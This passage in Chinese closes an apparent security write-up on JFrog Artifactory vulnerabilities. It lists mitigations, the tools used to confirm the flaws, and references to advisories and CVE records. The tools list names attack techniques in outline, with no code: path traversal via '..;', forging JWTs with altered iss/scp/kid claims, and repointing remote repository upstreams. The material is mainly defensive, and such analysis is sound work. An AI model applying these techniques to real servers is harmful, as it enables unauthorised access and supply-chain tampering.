- **收缩 stash 与导出面**（基于机制推导）：不需要 stash 的部署应禁用该已废弃特性或限制 `/artifactory/ui/stashResults` 的访问；导出路径在拼接完所有攻击者可控组件后规范化完整目标路径，并确认仍在导出根之下；读取 blob 前重新校验仓库 ACL。
- **统一路径解析**（基于机制推导）：反向代理与后端对同一请求采用一致的规范化与分号参数处理，避免 `..;` 只在其中一侧被解析；不要把 8081 暴露给不可信网络。
- **refresh 校验顺序**（基于机制推导）：先验签，再读 `iss` / `scp`；过期 token 的例外只按显式规则放行；拒绝非管理员 scope 的 refresh 请求。
- **仓库变更控制**（基于机制推导）：remote upstream URL 的修改走审批与审计；对 `-cache` 删除操作留日志；消费者侧保留锁文件（固定 URL 与 integrity），安装时按需禁用生命周期脚本。
- **密钥装载不变量**（基于机制推导）：空白/null join key 在遍历前和构造函数内双重拒绝；校验器同时检查编码、最小长度与熵，而不是只看十六进制语法。

## A.3 工具

- **curl**：路径类判定基本都靠它完成，关键是 `--path-as-is`（不打乱点段）、`-D` 存响应头（取 `Date` 定位时间戳）、`-c` / `-b` 维持 `SESSION` cookie。
- **JWT 编解码与签名工具**：构造 HS256 token、改 `iss` / `scp` / `kid`，用于 0x07 与 0x09 的判定。
- **sha256sum**：核对导出的 blob 与原始制品是否一致。
- **Artifactory 仓库配置与删除条目 API**：读取/修改 remote repository、删除 `-cache` 条目，用于 0x08 的验证。
- **Access 启动日志与访问日志**：核对 `Adding join key with kid: e3b0c442...` 告警、`registry/join` 的 201 响应与异常管理员活动。

## 参考资料

- [1] [Guillaume Quéré - Artifactory Hacking Guide](https://www.errno.fr/artifactory/Attacking_Artifactory)
- [2] [Daniil Vylegzhanin (NetSPI) - Stealing the Artifact: Chaining JFrog Artifactory Authentication, Authorization, Path Traversal, and URL Parsing Vulnerabilities](https://www.netspi.com/blog/technical-blog/red-teaming/stealing-the-artifact-jfrog-artifactory-vulnerability/)
- [3] [JFrog CNA record - CVE-2026-42018](https://www.cve.org/CVERecord?id=CVE-2026-42018)
- [4] [JFrog CNA record - CVE-2026-69107](https://www.cve.org/CVERecord?id=CVE-2026-69107)
- [5] [Bishop Fox - CVE-2026-82329: Unauthenticated Administrative Access in JFrog Artifactory via an Empty Cluster Join Key](https://bishopfox.com/blog/cve-2026-82329-unauthenticated-administrative-access-in-jfrog-artifactory-via-an-empty-cluster-join-key)
- [6] [JFrog Security Advisory - CVE-2026-82329](https://docs.jfrog.com/releases/docs/jfrog-security-advisories)
- [7] [JFrog Security Advisory - CVE-2026-65616](https://docs.jfrog.com/releases/docs/jfrog-security-advisories#cve-2026-65616---potential-privilege-escalation-to-jfrog-administrator-privileges)
- [8] [Hacktron - Reconstructing the Alleged OpenAI-to-Hugging Face Attack](https://hacktron.ai/blog/here-is-how-openai-model-hacked-huggingface)
- [9] [JFrog - Get Repository Configuration](https://docs.jfrog.com/artifactory/reference/getrepositoryconfiguration)
- [10] [JFrog - Update Repository Configuration](https://docs.jfrog.com/artifactory/reference/updaterepositoryconfiguration)
- [11] [JFrog - Delete Item](https://docs.jfrog.com/artifactory/reference/deleteitem)
- [12] [JFrog - Remote Repositories](https://docs.jfrog.com/artifactory/docs/remote-repositories)
- [13] [npm - Scripts and Lifecycle Order](https://docs.npmjs.com/misc/scripts/)
- [14] [npm - package-lock.json](https://docs.npmjs.com/files/package-lock.json/)